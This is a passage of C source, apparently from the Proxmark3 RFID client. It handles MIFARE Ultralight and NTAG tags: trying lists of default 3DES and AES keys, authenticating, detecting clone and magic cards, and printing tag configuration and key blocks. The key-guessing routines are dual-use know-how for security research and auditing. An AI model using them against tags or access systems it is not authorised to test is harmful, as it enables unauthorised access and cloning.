            if ((memcmp(&RndARndB[1], RndA, 7) == 0) &&
                    (RndARndB[0] == RndA[7])) {
                return PM3_SUCCESS;
            }
            break;
        default:
            return PM3_EINVARG;
    }
    return PM3_ESOFT;
}

int trace_mfuc_try_default_3des_keys(uint8_t **correct_key, int state, uint8_t (*authdata)[16]) {
    switch (state) {
        case 2:
            for (uint8_t i = 0; i < ARRAYLEN(default_3des_keys); ++i) {
                uint8_t *key = default_3des_keys[i];
                if (trace_mfuc_try_key(key, state, authdata) == PM3_SUCCESS) {
                    *correct_key = key;
                    return PM3_SUCCESS;
                }
            }
            break;
        case 3:
            return trace_mfuc_try_key(*correct_key, state, authdata);
            break;
        default:
            return PM3_EINVARG;
    }
    return PM3_ESOFT;
}

// param override,  means we override hw debug levels.
static int try_default_3des_keys(bool override, uint8_t **correct_key, bool use_fastread0) {

    uint8_t dbg_curr = DBG_NONE;
    if (override) {
        if (getDeviceDebugLevel(&dbg_curr) != PM3_SUCCESS) {
            return PM3_ESOFT;
        }

        if (setDeviceDebugLevel(DBG_NONE, false) != PM3_SUCCESS) {
            return PM3_ESOFT;
        }

    }
    int res = PM3_ESOFT;

    PrintAndLogEx(INFO, "");
    PrintAndLogEx(SUCCESS, "--- " _CYAN_("Known UL-C 3DES keys"));

    // all keys in one device command, one field setup
    mful_3passchk_t payload = {
        .key_index = MIFAREULC_KEY_INDEX,
        .firstchunk = 1,
        .lastchunk = 1,
        .segment = 4,
        .check_answer = 1,
        .use_fastread0 = use_fastread0,
        .nkeys = ARRAYLEN(default_3des_keys),
    };
    memcpy(payload.data, default_3des_keys, sizeof(default_3des_keys));

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU3P_CHKKEY, (uint8_t *)&payload, MIFAREU3P_CHKKEY_HEADER + sizeof(default_3des_keys));

    // reply is auths, ticks, found key
    PacketResponseNG resp;
    if (WaitForResponseTimeout(CMD_HF_MIFAREU3P_CHKKEY, &resp, 2500) &&
            resp.status == PM3_SUCCESS &&
            resp.length >= (sizeof(uint32_t) * 2) + MIFAREU3P_KEY_SIZE) {

        const uint8_t *found = resp.data.asBytes + (sizeof(uint32_t) * 2);
        for (uint8_t i = 0; i < ARRAYLEN(default_3des_keys); ++i) {
            if (memcmp(default_3des_keys[i], found, MIFAREU3P_KEY_SIZE) == 0) {
                *correct_key = default_3des_keys[i];
                res = PM3_SUCCESS;
                break;
            }
        }
    }

    if (override) {
        setDeviceDebugLevel(dbg_curr, false);
    }
    return res;
}

// param override,  means we override hw debug levels.
static int try_default_aes_keys(bool override, bool use_schann, bool use_fastread0) {

    uint8_t dbg_curr = DBG_NONE;
    if (override) {
        if (getDeviceDebugLevel(&dbg_curr) != PM3_SUCCESS) {
            return PM3_ESOFT;
        }

        if (setDeviceDebugLevel(DBG_NONE, false) != PM3_SUCCESS) {
            return PM3_ESOFT;
        }
    }

    int res = PM3_ESOFT;

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(SUCCESS, "--- " _CYAN_("Known UL-AES keys"));

    for (uint8_t i = 0; i < ARRAYLEN(default_aes_keys); ++i) {
        uint8_t *key = default_aes_keys[i];

        for (uint8_t keyno = 0; keyno < 3; keyno++) {

            if (ul3pass_authentication(key, keyno, true, 0, NULL, NULL, use_schann, true, true, use_fastread0, false, NULL, false, 0, NULL) == PM3_SUCCESS) {

                char keystr[20] = {0};
                switch (keyno) {
                    case 0:
                        sprintf(keystr, "Data key");
                        break;
                    case 1:
                        sprintf(keystr, "UID key");
                        break;
                    case 2:
                        sprintf(keystr, "Authenticity key");
                        break;
                    default:
                        break;
                }
                PrintAndLogEx(SUCCESS, "%02X " _YELLOW_("%16s") " - %s ( "_GREEN_("ok") " )"
                              , keyno
                              , keystr
                              , sprint_hex_inrow(key, 16)
                             );

                res = PM3_SUCCESS;
            }
        }
    }

    if (override) {
        setDeviceDebugLevel(dbg_curr, false);
    }
    return res;
}

static int ul_auth_select(iso14a_card_select_t *card, uint64_t tagtype, bool hasAuthKey, uint8_t *authkey, uint8_t *pack, uint8_t packSize, bool use_schann) {
    if (ul_select(card) == false) {
        return PM3_ESOFT;
    }
    bool use_fastread0 = false;
    if (hasAuthKey && (tagtype & MFU_TT_UL_C)) {
        //will select card automatically and close connection on error
        if (ul3pass_authentication(authkey, MIFAREULC_KEY_INDEX, false, 0, NULL, NULL, false, true, true, use_fastread0, false, NULL, false, 0, NULL) != PM3_SUCCESS) {
            PrintAndLogEx(WARNING, "Authentication Failed UL-C");
            return PM3_ESOFT;
        }
    } else if (hasAuthKey && (tagtype & MFU_TT_UL_AES)) {
        //will select card automatically and close connection on error
        if (ul3pass_authentication(authkey, 0, false, 0, NULL, NULL, use_schann, true, true, use_fastread0, false, NULL, false, 0, NULL) != PM3_SUCCESS) {
            PrintAndLogEx(WARNING, "Authentication Failed UL-AES");
            return PM3_ESOFT;
        }
    } else {
        if (hasAuthKey) {
            if (ulev1_requestAuthentication(authkey, pack, packSize) == PM3_EWRONGANSWER) {
                DropField();
                PrintAndLogEx(WARNING, "Authentication Failed UL-EV1/NTAG");
                return PM3_ESOFT;
            }
        }
    }
    return PM3_SUCCESS;
}

static int ntagtt_getTamperStatus(uint8_t *response, uint16_t responseLength) {
    uint8_t cmd[] = {NTAGTT_CMD_READ_TT, 0x00};
    return ul_send_cmd_raw(cmd, sizeof(cmd), response, responseLength, false);
}

// Every page write logs in again, test the key once before a loop of them.
// A wrong one would use up the limit of failed tries, and then the tag is locked for good
static bool mfu_test_key(uint64_t tagtype, uint8_t *key, bool use_schann) {

    iso14a_card_select_t card;
    uint8_t pack[4] = {0};
    bool ok = false;

    if (tagtype & (MFU_TT_UL_C | MFU_TT_UL_AES)) {
        ok = (ul_auth_select(&card, tagtype, true, key, pack, sizeof(pack), use_schann) == PM3_SUCCESS);
    } else if (ul_select(&card)) {
        // PACK and CRC, everything else is a failed login for the page writes too
        ok = (ulev1_requestAuthentication(key, pack, sizeof(pack)) == sizeof(pack));
    }
    DropField();

    if (ok == false) {
        PrintAndLogEx(FAILED, "Login failed, stopping here");
        PrintAndLogEx(HINT, "Hint: Check the key and the position of the tag");
    }
    return ok;
}

static int ulev1_getVersion(uint8_t *response, uint16_t responseLength, bool schann) {
    uint8_t cmd[] = {MIFARE_ULEV1_VERSION};
    return ul_send_cmd_raw(cmd, sizeof(cmd), response, responseLength, schann);
}

static int ulev1_readCounter(uint8_t counter, uint8_t *response, uint16_t responseLength, bool schann) {
    uint8_t cmd[] = {MIFARE_ULEV1_READ_CNT, counter};
    return ul_send_cmd_raw(cmd, sizeof(cmd), response, responseLength, schann);
}

static int ulev1_readTearing(uint8_t counter, uint8_t *response, uint16_t responseLength) {
    uint8_t cmd[] = {MIFARE_ULEV1_CHECKTEAR, counter};
    return ul_send_cmd_raw(cmd, sizeof(cmd), response, responseLength, false);
}

static int ulev1_readSignature(uint8_t *response, uint16_t responseLength, bool schann) {
    uint8_t cmd[] = {MIFARE_ULEV1_READSIG, 0x00};
    return ul_send_cmd_raw(cmd, sizeof(cmd), response, responseLength, schann);
}

// Fudan check checks for which error is given for a command with incorrect crc
// NXP UL chip responds with 01, fudan 00.
// other possible checks:
//  send a0 + crc
//  UL responds with 00, fudan doesn't respond
//  or
//  send a200 + crc
//  UL doesn't respond, fudan responds with 00
//  or
//  send 300000 + crc (read with extra byte(s))
//  UL responds with read of page 0, fudan doesn't respond.
//
// make sure field is off before calling this function
static long long unsigned int ul_fudan_check(void) {
    iso14a_card_select_t card;
    if (ul_select(&card) == false) {
        return MFU_TT_UL_ERROR;
    }

    uint8_t cmd[4] = {ISO14443A_CMD_READBLOCK, 0x00, 0x02, 0xa7}; // wrong crc on purpose, should be 0xa8
    clearCommandBuffer();
    SendIso14aReader(ISO14A_RAW | ISO14A_NO_DISCONNECT | ISO14A_NO_RATS, cmd, sizeof(cmd));
    PacketResponseNG resp;
    uint16_t rlen_810 = 0;
    if (WaitForIso14aReply(&resp, 1500, &rlen_810, NULL) == false) {
        return MFU_TT_UL_ERROR;
    }
    if (rlen_810 != 1) {
        return MFU_TT_UL_ERROR;
    }

    return (resp.data.asBytes[0] == 0)
           ? MFU_TT_FUDAN_UL : MFU_TT_UL; //if response == 0x00 then Fudan, else Genuine NXP
}

// FM11NT082C answers REQ_AUTH with a 4 byte random.
// Card must be selected, it is selected again if the probe fails
static bool ul_fm11nt082c_check(iso14a_card_select_t *card) {
    uint8_t cmd[] = {FUDAN_NT082C_REQ_AUTH};
    uint8_t resp[6] = {0};
    if (ul_send_cmd_raw(cmd, sizeof(cmd), resp, sizeof(resp), false) == sizeof(resp)) {
        return true;
    }

    DropField();
    ul_select(card);
    return false;
}

// FM11NT082C tag side is F(x) = rev(PRINTcipher48_enc(rev(x))), the reader only needs F^-1
static void fm11nt082c_inv(const uint8_t *key, const uint8_t *in, uint8_t *out) {
    uint8_t a[PRINTCIPHER48_BLOCK_SIZE], b[PRINTCIPHER48_BLOCK_SIZE];
    reverse_array_copy(in, sizeof(a), a);
    printcipher48_decrypt(key, a, b);
    reverse_array_copy(b, sizeof(b), out);
}

// ACT_AUTH, tag proves the key: token = F(RR32 || RT16). Card must be selected
static int fm11nt082c_act_auth(const uint8_t *key, bool *valid) {
    uint8_t cmd[5] = {FUDAN_NT082C_ACT_AUTH};
    for (uint8_t i = 1; i < sizeof(cmd); i++) {
        cmd[i] = rand() & 0xFF;
    }

    uint8_t resp[PRINTCIPHER48_BLOCK_SIZE + 2] = {0};
    if (ul_send_cmd_raw(cmd, sizeof(cmd), resp, sizeof(resp), false) != sizeof(resp)) {
        return PM3_EWRONGANSWER;
    }

    uint8_t plain[PRINTCIPHER48_BLOCK_SIZE];
    fm11nt082c_inv(key, resp, plain);
    *valid = (memcmp(plain, cmd + 1, 4) == 0);
    return PM3_SUCCESS;
}

// REQ_AUTH + AUTH, reader proves the key: token = F^-1(RR16 || RT32), ACK is AA AA. Card must be selected
static int fm11nt082c_auth(const uint8_t *key, bool *valid) {
    uint8_t cmd[1 + PRINTCIPHER48_BLOCK_SIZE] = {FUDAN_NT082C_REQ_AUTH};
    uint8_t rt[4 + 2] = {0};
    if (ul_send_cmd_raw(cmd, 1, rt, sizeof(rt), false) != sizeof(rt)) {
        return PM3_EWRONGANSWER;
    }

    uint8_t plain[PRINTCIPHER48_BLOCK_SIZE];
    plain[0] = rand() & 0xFF;
    plain[1] = rand() & 0xFF;
    memcpy(plain + 2, rt, 4);

    cmd[0] = FUDAN_NT082C_AUTH;
    fm11nt082c_inv(key, plain, cmd + 1);

    uint8_t resp[2 + 2] = {0};
    if (ul_send_cmd_raw(cmd, sizeof(cmd), resp, sizeof(resp), false) != sizeof(resp)) {
        return PM3_EWRONGANSWER;
    }

    *valid = ((resp[0] == 0xAA) && (resp[1] == 0xAA));
    return PM3_SUCCESS;
}

static int ul_print_default(uint8_t *data, uint8_t *real_uid) {

    uint8_t uid[7];
    uid[0] = data[0];
    uid[1] = data[1];
    uid[2] = data[2];
    uid[3] = data[4];
    uid[4] = data[5];
    uid[5] = data[6];
    uid[6] = data[7];
    bool mful_uid_layout = true;

    if (memcmp(uid, real_uid, 7) != 0) {
        mful_uid_layout = false;
    }
    PrintAndLogEx(SUCCESS, "       UID: " _GREEN_("%s"), sprint_hex(real_uid, 7));
    PrintAndLogEx(SUCCESS, "    UID[0]: %02X, %s",  real_uid[0], getTagInfo(real_uid[0]));
    if (real_uid[0] == 0x05 && ((real_uid[1] & 0xf0) >> 4) == 2) {   // is infineon and 66RxxP
        uint8_t chip = (data[8] & 0xC7); // 11000111  mask, bit 3,4,5 RFU
        switch (chip) {
            case 0xC2:
                PrintAndLogEx(SUCCESS, "   IC type: SLE 66R04P 770 Bytes");
                break; //77 pages
            case 0xC4:
                PrintAndLogEx(SUCCESS, "   IC type: SLE 66R16P 2560 Bytes");
                break; //256 pages
            case 0xC6:
                PrintAndLogEx(SUCCESS, "   IC type: SLE 66R32P 5120 Bytes");
                break; //512 pages /2 sectors
            default:
                PrintAndLogEx(SUCCESS, "   IC type: n/a ( %02X )", data[8]);
                break;
        }
    }
    if (mful_uid_layout) {
        // CT (cascade tag byte) 0x88 xor SN0 xor SN1 xor SN2
        int crc0 = 0x88 ^ uid[0] ^ uid[1] ^ uid[2];
        if (data[3] == crc0)
            PrintAndLogEx(SUCCESS, "      BCC0: %02X ( " _GREEN_("ok") " )", data[3]);
        else
            PrintAndLogEx(NORMAL, "      BCC0: %02X, crc should be %02X", data[3], crc0);

        int crc1 = uid[3] ^ uid[4] ^ uid[5] ^ uid[6];
        if (data[8] == crc1)
            PrintAndLogEx(SUCCESS, "      BCC1: %02X ( " _GREEN_("ok") " )", data[8]);
        else
            PrintAndLogEx(NORMAL, "      BCC1: %02X, crc should be %02X", data[8], crc1);
        if (uid[0] == 0x04) {
            PrintAndLogEx(SUCCESS, "  Internal: %02X ( %s )", data[9], (data[9] == 0x48) ? _GREEN_("default") : _RED_("not default"));
        } else if (uid[0] == 0x02) {
            PrintAndLogEx(SUCCESS, "  Sysblock: %02X ( %s )", data[9], (data[9] == 0x2C) ? _GREEN_("default") : _RED_("not default"));
        } else {
            PrintAndLogEx(SUCCESS, "  Internal: %02X", data[9]);
        }
    } else {
        PrintAndLogEx(SUCCESS, "Blocks 0-2: %s", sprint_hex(data + 0, 12));
    }

    PrintAndLogEx(SUCCESS, "      Lock: %s - %s",
                  sprint_hex(data + 10, 2),
                  sprint_bin(data + 10, 2)
                 );

    PrintAndLogEx(SUCCESS, "       OTP: " _YELLOW_("%s") " - %s",
                  sprint_hex(data + 12, 4),
                  sprint_bin(data + 12, 4)
                 );
    return PM3_SUCCESS;
}

static bool ndef_detect_message(const uint8_t *d, uint16_t n) {

    if (n < 17) {
        return false;
    }

    // start at OTP block and detect a CC container instead
    const uint8_t *p = d + (3 * MFU_BLOCK_SIZE);

    // no NDEF capability container
    if (p[0] != 0xE1 && p[0] != 0xF1) {
        return false;
    }

    p += 4;
    const uint8_t *end = d + n;

    // empty data area
    if (p[0] == 0x00) {
        return false;
    }

    while (p < end) {

        // NDEF terminator TLV (0xFE 0x00)
        if (p[0] == 0xFE && (p + 1) < end && p[1] == 0x00) {
            return true;
        }
        p++;
    }
    return false;
}

// Size of the NDEF data area, as announced by the Capability Container in block 3.
//
//   CC[0]  magic number, 0xE1  (0xF1 also accepted for NTAG I2C compatability)
//   CC[1]  mapping version and read/write access
//   CC[2]  MLEN, size of the data area expressed in units of 8 bytes
//   CC[3]  additional access conditions
//
// NFC Forum Type 2 Tag Operation defines the data area as 8 * MLEN bytes
// Returns the size in bytes, 0 when the CC announces no NDEF data area.
static uint16_t ndef_get_maxsize(const uint8_t *data) {

    // no NDEF capability container
    if (data[0] != 0xE1 && data[0] != 0xF1) {
        return 0;
    }

    return (uint16_t)data[2] * 8;
}

static int ndef_print_CC(uint8_t *data) {

    // no NDEF message
    if (data[0] != 0xE1 && data[0] != 0xF1) {
        return PM3_ESOFT;
    }

// NFC Forum Type 2 CC
// CC1 b7-4 major, b3-0 minor version
// CC3 b7-4 read access,  0 always, 8-E proprietary, others RFU
// CC3 b3-0 write access, 0 always, F never, 8-E proprietary, others RFU
    uint8_t cc_major = (data[1] & 0xF0) >> 4;
    uint8_t cc_minor = (data[1] & 0x0F);
    uint8_t cc_read  = (data[3] & 0xF0) >> 4;
    uint8_t cc_write = (data[3] & 0x0F);

    const char *rStr;
    if (cc_read == 0) {
        rStr = "Read access granted without any security";
    } else if (cc_read >= 8 && cc_read <= 0xE) {
        rStr = "Read access proprietary";
    } else {
        rStr = "Read access RFU";
    }

    const char *wStr;
    if (cc_write == 0) {
        wStr = "Write access granted without any security";
    } else if (cc_write == 0xF) {
        wStr = "No write access";
    } else if (cc_write >= 8) {
        wStr = "Write access proprietary";
    } else {
        wStr = "Write access RFU";
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("NDEF Message"));
    PrintAndLogEx(SUCCESS, "Capability Container: " _YELLOW_("%s"), sprint_hex_inrow(data, 4));
    PrintAndLogEx(SUCCESS, "  %02X: NDEF Magic Number", data[0]);

    PrintAndLogEx(SUCCESS, "  %02X: version %d.%d supported by tag", data[1], cc_major, cc_minor);

    PrintAndLogEx(SUCCESS, "  %02X: Physical Memory Size: %d bytes", data[2], data[2] * 8);
    if (data[2] == 0x06)
        PrintAndLogEx(SUCCESS, "  %02X: NDEF Memory Size: %d bytes", data[2], 48);
    else if (data[2] == 0x12)
        PrintAndLogEx(SUCCESS, "  %02X: NDEF Memory Size: %d bytes", data[2], 144);
    else if (data[2] == 0x3E)
        PrintAndLogEx(SUCCESS, "  %02X: NDEF Memory Size: %d bytes", data[2], 496);
    else if (data[2] == 0x6D)
        PrintAndLogEx(SUCCESS, "  %02X: NDEF Memory Size: %d bytes", data[2], 872);

    PrintAndLogEx(SUCCESS, "  %02X: %s", data[3], rStr);
    PrintAndLogEx(SUCCESS, "  %02X: %s", data[3], wStr);
    return PM3_SUCCESS;
}

int ul_print_type(uint64_t tagtype, uint8_t spaces) {

    if (spaces > 10) {
        spaces = 10;
    }

    char typestr[140];
    memset(typestr, 0x00, sizeof(typestr));

    if (tagtype & MFU_TT_UL)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight") " ( " _YELLOW_("MF0ICU1") " )", spaces, "");
    else if (tagtype & MFU_TT_UL_C)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight C") " ( " _YELLOW_("MF0ULC") " )", spaces, "");
    else if (tagtype & MFU_TT_UL_NANO_40)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight Nano 40bytes") " ( " _YELLOW_("MF0UNH00") " )", spaces, "");
    else if (tagtype & MFU_TT_UL_EV1_48)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight EV1 48bytes") " ( " _YELLOW_("MF0UL1101") " )", spaces, "");
    else if (tagtype & MFU_TT_UL_EV1_128)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight EV1 128bytes") " ( " _YELLOW_("MF0UL2101") " )", spaces, "");
    else if (tagtype & MFU_TT_UL_EV1)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight EV1 UNKNOWN"), spaces, "");
    else if (tagtype & MFU_TT_UL_AES)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("MIFARE Ultralight AES"), spaces, "");
    else if (tagtype & MFU_TT_NTAG)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG UNKNOWN"), spaces, "");
    else if (tagtype & MFU_TT_NTAG_203)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 203 144bytes") " ( " _YELLOW_("NT2H0301F0DT") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_210u)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 210u") " ( " _YELLOW_("micro") " ) " _YELLOW_("48bytes") " ( " _YELLOW_("NT2L1001G0DU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_210)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 210 48bytes") " ( " _YELLOW_("NT2L1011G0DU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_212)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 212 128bytes") " ( " _YELLOW_("NT2L1211G0DU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_213)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 213 144bytes") " ( " _YELLOW_("NT2H1311G0DU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_213_F)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 213F 144bytes") " ( " _YELLOW_("NT2H1311F0DTL") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_213_C)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 213C 144bytes") " ( " _YELLOW_("NT2H1311C1DTL") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_213_TT)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 213TT 144bytes") " ( " _YELLOW_("NT2H1311TTDU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_215)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 215 504bytes") " ( " _YELLOW_("NT2H1511G0DU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_216)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 216 888bytes") " ( " _YELLOW_("NT2H1611G0DU") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_216_F)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 216F 888bytes") " ( " _YELLOW_("NT2H1611F0DTL") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_223_DNA)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 223 DNA 144bytes") " ( " _YELLOW_("NT2H2331G0") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_223_DNA_SD)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 223 DNA StatusDetect 144bytes") " ( " _YELLOW_("NT2H2331S0") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_224_DNA)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 224 DNA 208bytes") " ( " _YELLOW_("NT2H2421G0") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_224_DNA_SD)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG 224 DNA StatusDetect 208bytes") " ( " _YELLOW_("NT2H2421S0") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_I2C_1K)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG I2C 888bytes") " ( " _YELLOW_("NT3H1101FHK") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_I2C_2K)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG I2C 1904bytes") " ( " _YELLOW_("NT3H1201FHK") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_I2C_1K_PLUS)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG I2C plus 888bytes") " ( " _YELLOW_("NT3H2111FHK") " )", spaces, "");
    else if (tagtype & MFU_TT_NTAG_I2C_2K_PLUS)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("NTAG I2C plus 1912bytes") " ( " _YELLOW_("NT3H2211FHK") " )", spaces, "");
    else if (tagtype & MFU_TT_MY_D)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("INFINEON my-d") " ( " _YELLOW_("SLE 66RxxS") " )", spaces, "");
    else if (tagtype & MFU_TT_MY_D_NFC)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("INFINEON my-d NFC") " ( " _YELLOW_("SLE 66RxxP") " )", spaces, "");
    else if (tagtype & MFU_TT_MY_D_MOVE)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("INFINEON my-d move") " ( " _YELLOW_("SLE 66R01P") " )", spaces, "");
    else if (tagtype & MFU_TT_MY_D_MOVE_NFC)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("INFINEON my-d move NFC") " ( " _YELLOW_("SLE 66R01P") " )", spaces, "");
    else if (tagtype & MFU_TT_MY_D_MOVE_LEAN)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("INFINEON my-d move lean") " ( " _YELLOW_("SLE 66R01L") " )", spaces, "");
    else if (tagtype & MFU_TT_FUDAN_UL)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("FUDAN Ultralight Compatible") " ( " _YELLOW_("or other compatible") " )", spaces, "");
    else if (tagtype & MFU_TT_ST25TN512)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("ST ST25TN512 64bytes"), spaces, "");
    else if (tagtype & MFU_TT_ST25TN01K)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("ST ST25TN01K 160bytes"), spaces, "");
    else if (tagtype & MFU_TT_FM11NT082C)
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("Fudan FM11NT082C 888bytes"), spaces, "");
    else
        snprintf(typestr, sizeof(typestr), "%*sTYPE: " _YELLOW_("Unknown %06" PRIx64), spaces, "", tagtype);



    bool ismagic = ((tagtype & MFU_TT_MAGIC) == MFU_TT_MAGIC);
    // clear magic flag
    tagtype &= ~(MFU_TT_MAGIC);

    if (ismagic) {
        snprintf(typestr + strlen(typestr), 4, " ( ");
    }

    snprintf(typestr + strlen(typestr), sizeof(typestr) - strlen(typestr), "%s", ((tagtype & MFU_TT_MAGIC_1A) == MFU_TT_MAGIC_1A) ? _GREEN_("Gen 1a") : "");
    snprintf(typestr + strlen(typestr), sizeof(typestr) - strlen(typestr), "%s", ((tagtype & MFU_TT_MAGIC_1B) == MFU_TT_MAGIC_1B) ? _GREEN_("Gen 1b") : "");
    snprintf(typestr + strlen(typestr), sizeof(typestr) - strlen(typestr), "%s", ((tagtype & MFU_TT_MAGIC_2) == MFU_TT_MAGIC_2) ? _GREEN_("Gen 2 / CUID") : "");
    snprintf(typestr + strlen(typestr), sizeof(typestr) - strlen(typestr), "%s", ((tagtype & MFU_TT_MAGIC_4) == MFU_TT_MAGIC_4) ? _GREEN_("USCUID-UL") : "");
    snprintf(typestr + strlen(typestr), sizeof(typestr) - strlen(typestr), "%s", ((tagtype & MFU_TT_MAGIC_NTAG) == MFU_TT_MAGIC_NTAG) ? _GREEN_("NTAG CUID") : "");
    snprintf(typestr + strlen(typestr), sizeof(typestr) - strlen(typestr), "%s", ((tagtype & MFU_TT_MAGIC_NTAG21X) == MFU_TT_MAGIC_NTAG21X) ? _GREEN_("NTAG21x") : "");


    if (ismagic) {
        snprintf(typestr + strlen(typestr), 4, " )");
    }

    PrintAndLogEx(SUCCESS, "%s", typestr);
    return PM3_SUCCESS;
}

// card must be selected
static int fm11nt082c_print_configuration(void) {

    uint8_t lock_auth0[16] = {0};
    uint8_t cfg[16] = {0};
    if ((ul_read(0xE0, lock_auth0, sizeof(lock_auth0), false) != sizeof(lock_auth0)) ||
            (ul_read(0xE4, cfg, sizeof(cfg), false) != sizeof(cfg))) {
        PrintAndLogEx(ERR, "Error: tag didn't answer to READ config");
        return PM3_ESOFT;
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Configuration"));

    // block E2 dynamic lock, E3 byte 3 AUTH0
    PrintAndLogEx(INFO, "     Dyn lock: %s", sprint_hex(lock_auth0 + 8, 3));

    uint8_t auth0 = lock_auth0[15];
    if ((auth0 == 0) || (auth0 > 0xE1)) {
        PrintAndLogEx(INFO, "        AUTH0: %02X ( no secure area )", auth0);
    } else {
        PrintAndLogEx(INFO, "        AUTH0: %02X ( secure area from block " _YELLOW_("0x%02X") " )", auth0, MAX(auth0, 4));
    }

    // block E4, USER_CFG0..2 + check byte
    bool cfg_ok = (cfg[3] == (uint8_t)~(cfg[0] ^ cfg[1] ^ cfg[2]));
    PrintAndLogEx(INFO, "     USER_CFG: " _YELLOW_("%s") "( %s )", sprint_hex(cfg, 4), cfg_ok ? _GREEN_("ok") : _RED_("fail, chip uses defaults"));

    PrintAndLogEx(INFO, "         Mode: %s", (cfg[0] & 0x01) ? "NC ( channel )" : "NT ( tag )");

    const char *proto[] = {"ISO14443-4", "ISO14443-3", "RFU", "RFU"};
    PrintAndLogEx(INFO, "     Protocol: %s", proto[(cfg[1] >> 2) & 0x03]);

    const char *vout[] = {"off", "off", "on at power-up", "VOUT_EN_CFG register"};
    PrintAndLogEx(INFO, "         VOUT: %s", vout[(cfg[0] >> 6) & 0x03]);

    const char *arb[] = {"no priority", "first come first served", "contact first", "contactless first"};
    PrintAndLogEx(INFO, "  Arbitration: %s", arb[(cfg[2] >> 4) & 0x03]);

    uint8_t cmd[] = {FUDAN_NT082C_READ_REG, 0xE0};
    uint8_t regs[18] = {0};
    if (ul_send_cmd_raw(cmd, sizeof(cmd), regs, sizeof(regs), false) == sizeof(regs)) {
        PrintAndLogEx(INFO, "    Registers: %s", sprint_hex(regs, 16));
    }
    return PM3_SUCCESS;
}

static int ulc_print_3deskey(uint8_t *data) {
    PrintAndLogEx(INFO, "    deskey1 [44/0x2C]: %s [%s]", sprint_hex(data, 4), sprint_ascii(data, 4));
    PrintAndLogEx(INFO, "    deskey1 [45/0x2D]: %s [%s]", sprint_hex(data + 4, 4), sprint_ascii(data + 4, 4));
    PrintAndLogEx(INFO, "    deskey2 [46/0x2E]: %s [%s]", sprint_hex(data + 8, 4), sprint_ascii(data + 8, 4));
    PrintAndLogEx(INFO, "    deskey2 [47/0x2F]: %s [%s]", sprint_hex(data + 12, 4), sprint_ascii(data + 12, 4));
    PrintAndLogEx(INFO, "3des key: " _GREEN_("%s"), sprint_hex_inrow(SwapEndian64(data, 16, 8), 16));
    return PM3_SUCCESS;
}

static int ulaes_print_key(uint8_t *data) {
    PrintAndLogEx(INFO, "    aeskey  [48/0x30]: %s [%s]", sprint_hex(data, 4), sprint_ascii(data, 4));
